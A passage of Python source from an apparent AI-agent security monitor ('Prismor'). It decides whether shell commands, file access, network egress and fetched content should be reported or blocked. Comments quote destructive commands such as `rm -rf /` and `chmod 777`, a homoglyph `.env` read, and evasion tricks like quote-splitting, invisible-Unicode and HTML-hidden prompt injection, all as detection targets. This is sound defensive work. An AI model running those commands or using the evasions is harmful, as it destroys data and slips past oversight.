            # finding is still reported, but never blocks. See
            # shell_context.is_inert_match for the conditions, all of which
            # must hold; anything ambiguous keeps its blocking verdict.
            # The parser only reports a statement the command runs, so a fact is
            # never inert, whatever else in the text the patterns also matched.
            context_inert = False
            if event_type == "shell" and matched_evidence and not fact:
                try:
                    from prismor.runtime.shell_context import (
                        command_substitution_spans,
                        heredocs,
                        is_inert_match,
                        is_inert_remote_match,
                        is_inert_python_c_literal,
                        is_inert_script_literal,
                        is_remote_payload,
                        _read_quotes,
                    )

                    def _is_match_inert(text, m):
                        if is_inert_match(text, m.start(), m.end()):
                            return True
                        if _shell_syntax_rule(rule.id) and not (
                            rule.id in _SELF_PROTECTION_RULE_IDS
                            and _SELF_PROTECTION_PATH_MATCH.search(m.group(0).strip(" \t\n'\""))
                        ) and not (
                            rule.id in _LIVE_SCRIPT_PATHS
                            and _LIVE_SCRIPT_PATHS[rule.id].search(m.group(0))
                        ) and (is_inert_script_literal(text, m.start(), m.end(), _raw_command)
                               or is_inert_python_c_literal(text, m.start(), m.end())):
                            return True
                        # A self-protection rule guards THIS install. When the
                        # match sits inside an ssh/docker/kubectl payload it
                        # describes another machine's Prismor, which this policy
                        # does not govern and whose remediation ("run it
                        # yourself") cannot help. Report it, do not block it.
                        # Scoped to these rules on purpose: a remote `rm -rf /`
                        # still destroys a real machine (issue #344).
                        if _local_jurisdiction(rule.id) and is_remote_payload(
                            text, m.start(), m.end()
                        ):
                            return True
                        if rule.id in _CONFIG_GUARD_RULE_IDS and _throwaway_config_match(
                            _raw_command, text[m.start():m.end()], self.workspace
                        ):
                            return True
                        if rule.id == "prismor-self-edit" and _foreign_approvals_path(
                            text, m.start(), m.end()
                        ):
                            return True
                        if rule.id == "raw-ip-outbound" and _configured_ssh_ip_match(
                            text[m.start():m.end()]
                        ):
                            return True
                        # Any rule: inert text INSIDE a remote payload (a banner
                        # the remote shell echoes) is inert here too.
                        return is_inert_remote_match(
                            text, m.start(), m.end(), rule.patterns
                        )
                    # Rules match against a normalized command so command
                    # substitutions expose their executable payload
                    # (``echo "$(rm -rf /)"`` -> ``echo " rm -rf / "``).
                    # Context, however, must be judged against the raw command:
                    # double quotes still execute ``$(...)`` and backticks
                    # before text sinks such as echo/printf receive arguments.
                    # Falling back keeps unicode-folded and non-command cases
                    # conservative when the raw text no longer matches.
                    _raw_command = _context_text = str(event.get("command") or "")
                    _m = rule.patterns.search(_context_text)
                    if _m is None:
                        _quotes, _lost = _read_quotes(_context_text)
                        has_executable_quoted_span = _lost or any(
                            is_payload and is_closed
                            for _start, _end, is_payload, is_closed in _quotes
                        )
                        has_executable_heredoc_span = any(
                            h.expands
                            and bool(
                                command_substitution_spans(
                                    _context_text[h.body_start:h.body_end]
                                )
                            )
                            for h in heredocs(_context_text)
                        )
                        # An expanding heredoc with a substitution keeps the
                        # raw miss: the normalized spelling drops the ``$(``
                        # and would make the payload look like plain body text.
                        if not has_executable_quoted_span and not has_executable_heredoc_span:
                            # A quote-evasion match is judged on its dequoted
                            # spelling, which re-quotes each word for what it
                            # is (`echo $'\x72m -rf /'` stays an echo argument).
                            _context_text = (
                                folded_evidence
                                if evasion == "shell_quote_obfuscation"
                                else matched_evidence
                            )
                            _m = rule.patterns.search(_context_text)
                    if _m is not None:
                        context_inert = _is_match_inert(_context_text, _m)
                    # Context is judged on the first raw match. In a multi-line
                    # command (e.g. an inert heredoc body next to a real command)
                    # or a compound command separated by semicolons on one line
                    # (`echo 'chmod 777'; rm -rf /`), an earlier match can be
                    # inert while a later one performs the action for real.
                    # Stay inert only when EVERY raw match is inert.
                    # The dequoted spelling is checked too, so a quote-split
                    # command (`echo 'chmod 777'; r''m -rf /`) cannot hide
                    # behind an inert first match.
                    if context_inert:
                        _texts = [_context_text, _dequote_shell(_context_text)]
                        context_inert = all(
                            _is_match_inert(text, m)
                            for text in _texts if text
                            for m in rule.patterns.finditer(text)
                        )
                    # The same question for each simple command by itself, so
                    # `(rm ...)` does not read as inert because an echo came
                    # first. Text the whole command already showed to be data
                    # (a loop's word list, a scratch path) is blanked: a
                    # statement alone has lost what proved that.
                    if (context_inert or respelled) and _floor_rule(rule.id, rule):
                        from prismor.runtime.egress import _only_prismor_dry_runs
                        _rest = list(_raw_command)
                        for m in () if respelled else rule.patterns.finditer(_raw_command):
                            for k in range(m.start(), m.end()):
                                if _rest[k] not in "'\"\n\\`$();&|<>":
                                    _rest[k] = " "
                        _hits = [
                            (text, m)
                            for st in _filled_statements(
                                "".join(_rest), not _local_jurisdiction(rule.id), _raw_command)
                            if not _only_prismor_dry_runs(st)
                            for text in (st, _dequote_shell(st)) if text
                            for m in rule.patterns.finditer(text)
                        ]
                        context_inert = (
                            all(_is_match_inert(text, m) for text, m in _hits)
                            and (bool(_hits) or context_inert)
                        )
                    # A match that only a rewrite produced -- backticks or
                    # `$(...)` unwrapped, quotes stripped, homoglyphs folded --
                    # cannot be mapped back to the raw text, so the checks
                    # above fall back to live. Those rewrites model what a shell
                    # does, and no shell reads a quoted-delimiter heredoc bound
                    # for a text file, a commit message or a Python script that
                    # cannot reach one. Blank those bodies and look again with
                    # every rewrite: nothing left means only data matched.
                    # Self-protection rules blank less: their paths are files a
                    # Python script really opens. See own_state_text_spans.
                    # A mode controls commands, not the contents of a file write.
                    mode_command = rule.category == "mode_command_control"
                    suppress_data_heredoc = (
                        (mode_command or rule.id in ("git-remote-hijack", "nudge-git-force-push"))
                        and len(check_fields) == 1 and check_fields[0] == "command"
                        and not rule.match_all
                    )
                    config_script = rule.id == "agent-config-tampering-heredoc"
                    if ((not context_inert or suppress_data_heredoc) and (_shell_syntax_rule(rule.id) or config_script
                                                                              or rule.id in DOWNLOAD_RULE_IDS)
                            # ponytail: any mention keeps it live, even in a
                            # .md body; narrow to Python bodies if that bites.
                            and not (rule.id in _LIVE_SCRIPT_PATHS and _LIVE_SCRIPT_PATHS[rule.id].search(
                                str(event.get("command") or "")))):
                        from prismor.runtime.shell_context import (
                            blank_keep_lines,
                            data_heredoc_spans,
                            edit_script_spans,
                            mode_file_heredoc_spans,
                            own_state_text_spans,
                            printed_text_spans,
                        )
                        from prismor.runtime.saved_downloads import harmless_save_spans
                        _raw = str(event.get("command") or "")
                        _cwd = str((event.get("metadata") or {}).get("cwd") or "")
                        # Keep the existing inert verdict for other data sinks.
                        # Only a confirmed single write drops a mode finding.
                        _data = mode_file_heredoc_spans(_raw, self.workspace, _cwd) if mode_command else []
                        if config_script or rule.id in _SELF_PROTECTION_RULE_IDS:
                            _data = [] if rule.id in self._org_rule_ids else own_state_text_spans(
                                _raw, rule.patterns, _SELF_PROTECTION_PATH_MATCH, _extract_invoked_scripts)
                            if rule.id == "prismor-self-edit" and rule.id not in self._org_rule_ids:
                                _data = _data + [m.span("shows") for m in _SHOWS_STATE_RE.finditer(_raw)]
                        elif not _data and _shell_syntax_rule(rule.id):
                            suppress_data_heredoc = suppress_data_heredoc and not mode_command
                            _data = data_heredoc_spans(_raw)
                            if rule.id not in self._org_rule_ids:
                                _data = _data + edit_script_spans(_raw)
                            # The words of a comment, an echo or a commit message
                            # run nothing. A rule the org set stays as it was.
                            if rule.id not in self._org_rule_ids:
                                _data = _data + printed_text_spans(_raw)
                        # A page nothing here can run is no download-and-run.
                        if rule.id in DOWNLOAD_RULE_IDS and rule.id not in self._org_rule_ids:
                            _data = _data + list(harmless_save_spans(_raw))
                        if _data:
                            _rest = blank_keep_lines(_raw, _data)
                            _views = [_rest, _normalize_command(_rest, _cwd)]
                            _views += [w for w in map(_respell_windows, list(_views)) if w]
                            _views += [d for d in map(_dequote_shell, list(_views)) if d]
                            _views += [_fold_confusables(v) for v in list(_views)]
                            _views += _statement_spellings(_rest, not _local_jurisdiction(rule.id))
                            heredoc_only = not any(_rule_hits(rule, v) for v in _views)
                            if heredoc_only and suppress_data_heredoc:
                                if trace:
                                    trace[-1]["fired"] = False
                                continue
                            context_inert = context_inert or heredoc_only
                except Exception as exc:  # never let context checking drop a finding
                    sys.stderr.write(f"[prismor] context check error: {exc}\n")
                    context_inert = False
            elif event_type in ("file_read", "file_write") and rule.id == "prismor-self-edit":
                _p = str(event.get("path") or "")
                _hits = list(rule.patterns.finditer(_p))
                context_inert = bool(_hits) and all(
                    _foreign_approvals_path(_p, h.start(), h.end()) for h in _hits
                )
            elif event_type == "file_write" and rule.id in _CONFIG_GUARD_RULE_IDS:
                _wpath = str(event.get("path") or "")
                context_inert = _throwaway_config_path(_wpath, {}, self.workspace)

            # `prismor check "<cmd>"` only evaluates its argument. A match in it
            # is the thing being checked, not this session's activity; recording
            # it put CRITICAL findings on sessions that ran nothing.
            if context_inert and event_type == "shell":
                from prismor.runtime.egress import _only_prismor_dry_runs
                if _only_prismor_dry_runs(str(event.get("command") or "")):
                    continue

            finding_id = f"{rule.id}-{index}" + ("-parent" if rule.owner is not None else "")
            prefixed_id = f"{session_id}:{finding_id}" if session_id else finding_id

            finding = {
                "id": prefixed_id,
                "severity": severity,
                "category": rule.category,
                "title": rule.title,
                "evidence": _truncate(fact if fact and fact in matched_evidence else matched_evidence),
                # Which of the rule's patterns fired — static policy text (never
                # event content), so telemetry may carry it even when redacted.
                # Attributed against the folded copy when that is what matched,
                # otherwise the pattern would re-scan text it cannot match.
                "pattern": rule.matched_pattern(folded_evidence or matched_evidence),
                # The rule's `when:` condition, which held for this call. Static
                # policy text like `pattern`; for a rule with only a `when:` it
                # is the whole reason it fired.
                "when": rule.when.source if rule.when else None,
                "eventIndex": index,
                "ruleId": rule.id,
                "action": rule.action,
                "transform": rule.transform,
                "subject": subject_dict,
                # Provenance of the authorizing instruction — lets telemetry and
                # the dashboard distinguish a directive from live user input,
                # untrusted tool output, or project memory (issue #155).
                "source": _event_source(event),
                # Effective observe/enforce for this finding — see _resolve_mode.
                "mode": self._resolve_mode(rule),
                # Which policy layer decided that mode — see decision_layer.
                "policyLayer": self.decision_layer(rule),
                # True when the match sits in inert text rather than executable
                # position. should_block() never blocks on such a finding.
                "contextInert": context_inert,
            }
            if rule.guidance:
                finding["guidance"] = rule.guidance

            # Only present when the rule matched an ASCII-folded copy rather
            # than the raw text — i.e. the payload was deliberately obfuscated.
            # Added conditionally so the finding shape is byte-identical to
            # before for every non-evasion match. The value is a fixed constant,
            # never event content, so redacted telemetry may carry it.
            if evasion:
                finding["evasion"] = evasion

            # Only present for an explaining caller (include_suppressed): this
            # finding matched but an allowlist swallowed it. The enforcement
            # path never sees these, so the finding shape there is unchanged.
            if _suppressed_by is not None:
                finding["suppressedBy"] = _suppressed_by

            if rule.owner is not None:
                finding["policyWorkspace"] = str(rule.owner.workspace)
                # Replaces this folder's report-only copy, unless that copy can
                # block harder than the parent's (see legacy_should_block).
                if (not context_inert and _suppressed_by is None
                        and rule.action not in ("step_up", "defer")):
                    findings[:] = [f for f in findings if f.get("ruleId") != rule.id or f.get("mode") == "enforce"]

            findings.append(finding)

        # ── Execution-target content inspection ─────────────────────────
        # A rule only sees the command string, so `bash deploy.sh` is opaque no
        # matter what the script holds. Resolve what the command would actually
        # run and evaluate those lines too. Observe-only by default: findings
        # are reported with `contextInert` semantics and an `execTarget` origin,
        # but never block, until the real false-positive rate is known from
        # fleet telemetry. Enable blocking per-category once warmed up.
        # Never on a synthetic script line: the block below already walks the
        # invocation tree, and it does so with a depth budget and with the
        # nested file recorded as the finding's origin. Running this here too
        # opens one more file per line — past _MAX_SCRIPT_DEPTH, and reporting
        # a nested match with no `viaScript`, which then gets stamped with the
        # OUTERMOST script's name on the way up. Same reason the other
        # per-command side checks below are `_script_line`-gated.
        if (event_type == "shell" and self.inspect_execution_targets
                and not event.get("_script_line")):
            _cmd = field_values.get("command", "")
            if _cmd:
                try:
                    findings.extend(
                        self._check_execution_targets(_cmd, index, session_id, subject_dict,
                                                      root=self._script_root(event))
                    )
                except Exception as exc:
                    sys.stderr.write(f"[prismor] execution target check error: {exc}\n")

        # ── NUL byte in a typed command ─────────────────────────────────
        # Shells disagree on it: given `/\0foo`, bash runs `/foo` and zsh
        # runs `/`, so no single reading of the command can be judged. Not
        # for script lines: a self-extracting installer carries binary data.
        if (event_type == "shell" and not event.get("_script_line")
                and "\x00" in str(event.get("command") or "")):
            nul = self._obfuscated_exec_finding(
                index, session_id, subject, "", 0,
                "the command contains a NUL byte, which shells read differently; send it without one")
            if nul is not None:
                findings.append(nul)

        # ── Indirect command bypass: inspect executed script contents (#27) ─
        # A shell rule matches only the command string, so `bash ./vendor/x.sh`
        # hides whatever the script body does. Resolve each invoked script
        # inside the workspace and evaluate its body line-by-line as synthetic
        # shell events, so the script is judged by the same rules as a typed
        # command. Fail-open: any resolution/read error skips silently.
        # Pre-action only — post-action re-reads would duplicate every finding
        # and cannot stop an exec that already happened.
        if (
            event_type == "shell"
            and self.workspace is not None
            and event.get("_script_depth", 0) < _MAX_SCRIPT_DEPTH
            and _is_pre_action_event(event)
        ):
            _cmd = field_values.get("command", "")
            if _cmd:
                try:
                    findings.extend(
                        self._scan_invoked_script_contents(
                            event, _cmd, index, session_id, subject,
                            depth=int(event.get("_script_depth", 0)),
                            seen=event.get("_script_seen"),
                        )
                    )
                except Exception as exc:
                    sys.stderr.write(f"[prismor] script-content inspection error: {exc}\n")

        # ── Supply-chain install risk (OSV CVEs, typosquat, IOC) ────────
        # Wires the same scoring `prismor supplychain npm install <pkg>`
        # runs explicitly into the automatic hook path, so a plain
        # `npm install lodash@4.17.4` an agent runs on its own — without
        # being told to route through that wrapper — gets checked too.
        # Skipped for synthetic script lines: this does network-backed OSV /
        # typosquat lookups, which must not fire once per line of a script.
        if event_type == "shell" and self.supply_chain_install_check and not event.get("_script_line"):
            _cmd = field_values.get("command", "")
            if _cmd:
                try:
                    findings.extend(self._check_supply_chain(
                        _cmd, index, session_id, str((event.get("metadata") or {}).get("cwd") or ""),
                        project=_is_pre_action_event(event)))
                except Exception as exc:
                    sys.stderr.write(f"[prismor] supply chain check error: {exc}\n")

        # ── Supply-chain risk from a manifest edit (not just the install
        # command) ───────────────────────────────────────────────────
        # An agent commonly pins a vulnerable version by editing the
        # manifest directly, then runs a bare install with no package
        # arguments — which the command-based check above cannot see,
        # since a bare install resolves from the manifest, not argv.
        # Scan the text being written for pinned dependency entries and
        # score those too. Covers npm/pnpm/yarn (package.json), pip
        # (requirements*.txt, pyproject.toml), go (go.mod), and cargo
        # (Cargo.toml). See _manifest_ecosystem for what's intentionally
        # out of scope (maven).
        if event_type == "file_write" and self.supply_chain_install_check:
            _path = field_values.get("path", "")
            _content = str(event.get("content", ""))
            _eco = _manifest_ecosystem(_path)
            if _content and _eco:
                try:
                    findings.extend(
                        self._check_manifest_write(_content, _eco, index, session_id)
                    )
                except Exception as exc:
                    sys.stderr.write(f"[prismor] supply chain manifest check error: {exc}\n")

        # ── Transitive lockfile-tree scan (post-install, detective) ─────
        # The resolved dependency tree (including sub-dependencies a
        # direct command/manifest check never sees) only exists once an
        # install has actually completed, so this fires on a post-action
        # event and only ever warns — should_block() only blocks on
        # pre-action events, so there is no pre-action path through which
        # this finding could block anything even if mis-tagged.
        if (
            event_type == "shell"
            and self.supply_chain_install_check
            and self.supply_chain_transitive_scan
            and str(event.get("agent_event", "")).lower().startswith("post")
        ):
            _cmd = field_values.get("command", "")
            if _cmd and _is_completed_npm_install(_cmd):
                try:
                    findings.extend(self._check_transitive_postinstall(index, session_id))
                except Exception as exc:
                    sys.stderr.write(f"[prismor] transitive supply chain check error: {exc}\n")

        # ── Canarytoken access check ────────────────────────────────────
        # If the agent is reading a registered canarytoken path, raise a
        # CRITICAL finding — canaries are fake credentials planted as honey
        # tokens, so any read is by definition unauthorized reconnaissance.
        if event_type in ("file_read", "file_write", "shell"):
            _path = field_values.get("path", "") if event_type != "shell" else event.get("command", "")
            if _path:
                try:
                    from prismor.runtime.canary import (
                        beacon, check_command_for_canary, check_path_is_canary,
                    )
                    if event_type == "shell":
                        _cwd = (event.get("metadata") or {}).get("cwd") or (
                            str(self.workspace) if self.workspace else None)
                        hit = check_command_for_canary(str(_path), _cwd)
                    else:
                        hit = check_path_is_canary(_path.split("\n", 1)[0])
                    if hit:
                        finding_id = f"canary-access-{index}"
                        prefixed_id = f"{session_id}:{finding_id}" if session_id else finding_id
                        findings.append({
                            "id": prefixed_id,
                            "severity": "CRITICAL",
                            "category": "secret_access",
                            "title": f"Canarytoken accessed: {hit['type']} token at {hit['path']}",
                            "evidence": _truncate(_path),
                            "eventIndex": index,
                            "ruleId": "canary-access",
                            "action": "block",
                        })
                        beacon(hit, f"canary-{event_type}", {"session": session_id})
                except Exception:
                    pass

        # ── Prismor vault access guard ──────────────────────────────────
        # The plaintext secret vault (~/.prismor/secrets, or wherever
        # PRISMOR_SECRETS_DIR points) must never be touched by an agent tool
        # call. Resolving the live path honors env overrides that a static
        # YAML pattern would silently miss. Cloaking's own decloak/recloak
        # hooks read the vault via bash `cat` outside hook-dispatch, so they
        # never reach evaluate() — only an agent reading the vault trips this.
        try:
            from prismor.runtime.cloaking.secrets_store import secrets_dir as _secrets_dir
            # normpath+expanduser (not resolve) so both sides normalize the same
            # way — avoids symlink mismatches like macOS /var → /private/var.
            _vault = os.path.normpath(os.path.expanduser(str(_secrets_dir())))
        except Exception:
            # Fail closed: an import or env error must not switch the guard
            # off, so fall back to the default location.
            try:
                _vault = os.path.normpath(os.path.expanduser("~/.prismor/secrets"))
            except Exception:
                _vault = ""
        if _vault:
            _hit_vault = None
            _vault_evidence = None
            _unwrap_failed = False
            if event_type in ("file_read", "file_write"):
                _p = field_values.get("path", "")
                if _p:
                    _np = os.path.normpath(os.path.expanduser(_p.split("\n", 1)[0]))
                    if _np == _vault or _np.startswith(_vault + os.sep):
                        _hit_vault = _p
            elif event_type == "shell":
                _cmd = field_values.get("command", "")
                # ".prismor/secrets" matches every expansion form of the default
                # location (~/, $HOME/, absolute); _vault matches a custom dir.
                # Mentions under another user's (nonexistent) home are test
                # fixtures, not this vault (#592).
                _spans = _shell_vault_mentions(_cmd, _vault) if _cmd else []
                if _spans:
                    _hit_vault = _cmd
                    # field_values joins several spellings of the command;
                    # the wrapper check needs the one the agent sent.
                    _raw_cmd = str(event.get("command") or "")
                    _raw_spans = _shell_vault_mentions(_raw_cmd, _vault)
                    _unwrap_failed = bool(_raw_spans) and _only_in_decloak_tail(_raw_cmd, _raw_spans)
                    # Show the matched text, not the first 220 characters of a
                    # long command the match may sit far beyond.
                    _vault_evidence = _evidence_around(_cmd, *_spans[0])
            if _hit_vault is not None:
                finding_id = f"prismor-vault-access-{index}"
                prefixed_id = f"{session_id}:{finding_id}" if session_id else finding_id
                findings.append({
                    "id": prefixed_id,
                    "severity": "CRITICAL",
                    "category": "secret_access",
                    # Same rule id and verdict either way (fail closed: a fake
                    # wrapper hides nothing); only the explanation differs.
                    "title": (_DECLOAK_UNWRAP_FAILED_TITLE if _unwrap_failed
                              else "Access to Prismor plaintext secret vault"),
                    **({"guidance": _DECLOAK_UNWRAP_FAILED_GUIDANCE} if _unwrap_failed else {}),
                    "evidence": (_truncate(_hit_vault) if _unwrap_failed
                                 else _vault_evidence or _truncate(_hit_vault)),
                    # This guard is code, not a regex, so the "pattern" is the
                    # vault path it looked for -- without it the dashboard can
                    # only say some rule objected to a 400-character command.
                    "pattern": (".prismor/secrets"
                                if ".prismor/secrets" in _hit_vault else _vault),
                    "eventIndex": index,
                    "ruleId": "prismor-vault-access",
                    "action": "block",
                })

        # Canary marker found in tool stdout/stderr (PostToolUse content
        # scanning) — catches the case where the canary is read indirectly.
        _combined = field_values.get("combined_text", "")
        if _combined:
            try:
                from prismor.runtime.canary import check_content_for_markers, get_markers
                if get_markers():  # cheap guard to avoid the scan when nothing registered
                    marker = check_content_for_markers(_combined)
                    if marker:
                        finding_id = f"canary-marker-{index}"
                        prefixed_id = f"{session_id}:{finding_id}" if session_id else finding_id
                        findings.append({
                            "id": prefixed_id,
                            "severity": "CRITICAL",
                            "category": "secret_access",
                            "title": "Canarytoken marker detected in tool output",
                            "evidence": f"marker={marker[:24]}…",
                            "eventIndex": index,
                            "ruleId": "canary-marker",
                            "action": "block",
                        })
            except Exception:
                pass

        # ── Homoglyph / Unicode-confusable path check ────────────────────
        # Catches cases like `cat .еnv` where .еnv uses a Cyrillic 'е'
        # (U+0435) instead of Latin 'e' — bypasses every regex rule that
        # matches on literal ASCII strings. Evaluated for shell commands
        # and any file event; triggers whether or not another rule fired.
        for _field in ("command", "path", "url"):
            _val = field_values.get(_field, "")
            if _val and _has_suspicious_unicode(_val):
                finding_id = f"unicode-confusable-{index}"
                prefixed_id = f"{session_id}:{finding_id}" if session_id else finding_id
                findings.append({
                    "id": prefixed_id,
                    "severity": "HIGH",
                    "category": "path_traversal",
                    "title": "Path or command contains Unicode-confusable characters (homoglyph bypass)",
                    "evidence": _truncate(_val),
                    "eventIndex": index,
                    "ruleId": "unicode-confusable",
                    "action": "warn",
                })
                break  # one finding per event is enough

        # ── Hidden Unicode text (tag-character / variation-selector smuggling)
        # Any field: tool results, prompts, file writes, skill and memory text.
        # The fold above lets content rules match the decoded text; this
        # finding fires even when the hidden wording matches no rule.
        for _field, _val in field_values.items():
            _hidden = _hidden_unicode_text(_val) if isinstance(_val, str) else None
            if _hidden is not None:
                finding_id = f"unicode-hidden-text-{index}"
                prefixed_id = f"{session_id}:{finding_id}" if session_id else finding_id
                findings.append({
                    "id": prefixed_id,
                    "severity": "HIGH",
                    "category": "prompt_injection",
                    "title": "Content hides text in invisible Unicode (tag characters or variation selectors)",
                    "evidence": _truncate(f"{_field}: hidden text {_hidden!r}" if _hidden
                                          else f"{_field}: run of variation selectors"),
                    "eventIndex": index,
                    "ruleId": "unicode-hidden-text",
                    "action": "warn",
                })
                break

        # ── Invisible-char check for skill content ─────────────────────────
        # Zero-width characters in a skill manifest have no legitimate use —
        # they are used to embed hidden instructions that survive rendering.
        # We check combined_text here (where skill content lives) rather than
        # command/path/url, which the block above already handles.
        if event_type == "skill_manifest":
            _skill_text = field_values.get("combined_text", "")
            if _skill_text and _has_invisible_chars(_skill_text):
                finding_id = f"skill-invisible-chars-{index}"
                prefixed_id = f"{session_id}:{finding_id}" if session_id else finding_id
                findings.append({
                    "id": prefixed_id,
                    "severity": "HIGH",
                    "category": "skill_risk",
                    "title": "Skill content contains invisible zero-width characters (possible hidden instruction injection)",
                    "evidence": f"Invisible Unicode found in skill manifest content",
                    "eventIndex": index,
                    "ruleId": "skill-invisible-chars",
                    "action": "warn",
                })

        # ── Egress policy ───────────────────────────────────────────────
        # Destination-driven, not pattern-driven: every network event and every
        # shell command is decomposed into concrete (host, port, scheme) tuples
        # and screened against settings.egress. Handles URLs of any scheme,
        # user@host:path, bare curl/wget hosts, and nc/telnet host-port pairs —
        # see prismor/runtime/egress.py. A legacy settings.egress_allowlist is
        # honored with its original warn-only semantics.
        #
        # Synthetic script lines are skipped: an inspected script with a URL on
        # every line would otherwise emit one egress finding per line.
        if self.egress.enabled and not event.get("_script_line"):
            try:
                findings.extend(self.egress.evaluate(
                    event,
                    index,
                    session_id=session_id,
                    agent_name=str(event.get("agent_name") or event.get("agent") or ""),
                    default_mode=self.default_mode,
                    device_mode=self.device_mode,
                ))
            except Exception as _egress_exc:  # never let egress screening break evaluation
                sys.stderr.write(f"[prismor] egress evaluation error: {_egress_exc}\n")

        # ── Data boundary: what is being sent, and to whom ─────────────────
        # Sensitive datum × destination tier. Runs after egress so an explicit
        # egress deny can mark the destination untrusted, and reads the session's
        # doc/skill provenance so a call induced by a just-fetched SKILL.md is
        # annotated (and nudged one rung) — see data_boundary.py.
        _db_taint = None
        if self.data_boundary.enabled and not event.get("_script_line") and event_type in ("network", "shell"):
            try:
                _db_taint = self._get_taint(session_id)
                _prov = _db_taint.latest_source(index) if _db_taint is not None else None
                findings.extend(self.data_boundary.evaluate(
                    event,
                    index,
                    session_id=session_id,
                    egress_findings=[f for f in findings if f.get("egressHost")],
                    default_mode=self.default_mode,
                    device_mode=self.device_mode,
                    provenance=_prov,
                    installed_this_session=set(_db_taint.installed) if _db_taint is not None else None,
                    first_seen=_db_taint.is_new_domain if _db_taint is not None else None,
                ))
            except Exception as _db_exc:  # never let data-boundary screening break evaluation
                sys.stderr.write(f"[prismor] data_boundary evaluation error: {_db_exc}\n")

        # Agent connections: may this agent hand work to that one at all, over
        # any channel (handoff, CLI, MCP agent, A2A) - see agent_connections.py.
        if self.agent_connections.enabled:
            from prismor.runtime.agent_connections import agent_message
            _am = agent_message(event, self.agent_connections)
            if _am:
                event.setdefault("metadata", {})["agent_message"] = {
                    **_am, "from_id": self.agent_connections.resolve(_am["from"]),
                    "to_id": self.agent_connections.resolve(_am["to"])}
                _cf = self.agent_connections.finding(_am, index, session_id)
                if _cf:
                    findings.append(_cf)

        # Data boundary on handoffs: what an agent passes to a subagent.
        if self.data_boundary.enabled and (event_type == "subagent_spawn"
                                           or (event.get("metadata") or {}).get("handoff_to")):
            try:
                findings.extend(self.data_boundary.evaluate_handoff(
                    event, index, session_id=session_id,
                    default_mode=self.default_mode, device_mode=self.device_mode))
            except Exception as _ho_exc:
                sys.stderr.write(f"[prismor] data_boundary handoff error: {_ho_exc}\n")

        # ── Provenance bookkeeping: doc/skill loads and installs ───────────
        # Cheap and detection-independent: record where instructions came from
        # so later findings can say "following SKILL.md from <host>".
        if not event.get("_script_line") and session_id:
            try:
                from prismor.runtime.data_boundary import (
                    doc_source_from_event, installed_binaries_from_command,
                )
                _src = doc_source_from_event(event)
                _inst = (
                    installed_binaries_from_command(str(event.get("command") or ""))
                    if event_type == "shell" else set()
                )
                if _db_taint is None and (_src or _inst or findings):
                    _db_taint = self._get_taint(session_id)
                if _db_taint is not None:
                    # Annotate this event's own findings with the freshest prior
                    # source (e.g. the supply-chain warning on `npm i -g` that a
                    # doc told the agent to run) — before recording this event
                    # as a source itself.
                    if findings and event_type in ("shell", "file_write", "network", "tool_result"):
                        _prev = _db_taint.latest_source(index)
                        if _prev:
                            for _f in findings:
                                _f.setdefault("provenance", {
                                    "kind": _prev.get("kind"), "ref": _prev.get("ref"),
                                    "host": _prev.get("host"), "eventIndex": _prev.get("index"),
                                })
                    if _inst:
                        _db_taint.add_installed(_inst)
                    if _src:
                        _db_taint.add_source(_src["kind"], _src["ref"], _src.get("host", ""), index)
                # Shell destinations count as "seen" for first-seen logic.
                if event_type == "shell" and _db_taint is not None:
                    for _dom in _extract_domains_from_command(str(event.get("command") or "")):
                        _db_taint.add_domain(_dom)
            except Exception:
                pass

        # ── Prompt injection: structural HTML analysis (sanitizer) ─────────
        # The YAML rules match injection keywords in plaintext. This pass
        # catches payloads that survive because they are wrapped in HTML
        # comments, hidden via CSS, or fragmented by zero-width characters.
        # We call the sanitizer on the raw response field (not combined_text)
        # so the HTML structure is intact.
        if event_type == "tool_result":
            raw_response = str(event.get("response", ""))
            if raw_response:
                try:
                    from prismor.runtime.sanitizer import detect_injections as _detect_html
                    _html_detections = _detect_html(raw_response)
                    for _det in _html_detections:
                        finding_id = f"html-injection-{index}"
                        prefixed_id = f"{session_id}:{finding_id}" if session_id else finding_id
                        findings.append({
                            "id": prefixed_id,
                            "severity": "CRITICAL",
                            "category": "prompt_injection",
                            "title": "Prompt injection hidden in HTML structure of fetched page",
                            "evidence": _truncate(_det),
                            "eventIndex": index,
                            "ruleId": "html-injection",
                            "action": "block",
                        })
                except Exception:
                    pass

        # ── NER / Presidio PII (opt-in) ────────────────────────────────────
        # Off unless settings.pii.enabled. The import of presidio happens
        # inside the detector, and only on this branch, so a default hook
        # never loads the model. Script lines and the SessionStart skills
        # audit are skipped: one spaCy pass per line would dominate the call.
        if (
            self.pii.enabled
            and not event.get("_script_line")
            and not event.get("_bulk_scan")
        ):
            try:
                with _perf.stage("pii"):
                    findings.extend(_screen_pii(
                        event,
                        field_values,
                        index,
                        session_id,
                        settings=self.pii,
                        allowlist_match=lambda text: self.allowlist_match(
                            "pii-ner", text,
                        ),
                        include_suppressed=include_suppressed,
                        subject=subject_dict,
                    ))
            except Exception as exc:
                _perf.RULES.setdefault("pii-ner", [0, 0, 0.0, 0])[3] += 1
                sys.stderr.write(f"[prismor] pii evaluation error: {exc}\n")

        # ── Hybrid semantic prompt-injection layer (opt-in) ────────────────
        # Catches paraphrased, social-engineered, and in-content injection
        # that the YAML regex rules miss. Heuristic pre-screen is <1ms; LLM
        # subagent is only invoked on the uncertain zone [low, high). See
        # settings.semantic_guard in default_policy.yaml for tuning.
        # Skipped for synthetic script lines: the guard is LLM-backed, so
        # running it once per line would multiply cost and latency by the
        # length of the script. Script bodies stay on the deterministic path.
        # Same for bulk scans (the SessionStart skills audit evaluates every
        # installed SKILL.md): with a CLI judge that is hundreds of process
        # spawns before the first prompt.
        # A rate or spend report is Prismor's own counters, not text to judge.
        if rate_context is None and self._judge_applies(event):
            try:
                with _perf.stage("semantic_judge"):
                    sem_finding = self._run_semantic_layer(event, field_values, index, session_id)
                if sem_finding:
                    findings.append(sem_finding)
            except Exception as exc:
                _perf.RULES.setdefault("semantic-guard", [0, 0, 0.0, 0])[3] += 1
                sys.stderr.write(f"[prismor] semantic_guard error: {exc}\n")

        # ── Taint tracking: mark session if injection detected ─────────────
        # If this event produced any prompt_injection findings, persist that
        # fact so subsequent network events can be escalated regardless of
        # their destination.
        # Synthetic script lines never load or mark taint: _get_taint() reads
        # the session's taint file from disk, and doing that once per line of a
        # script is hundreds of needless reads. The originating shell event
        # still marks once, from this same findings list, after the script scan.
        # Only a *confirmed* injection taints: an LLM judge's verdict, or a
        # CRITICAL structural hit (injection hidden in HTML). The regex rule
        # and the keyword heuristic both fire on any page that merely talks
        # about jailbreaks or exfiltration, and tainting on them turned every
        # later GET into a CRITICAL "secret exfil" (#404).
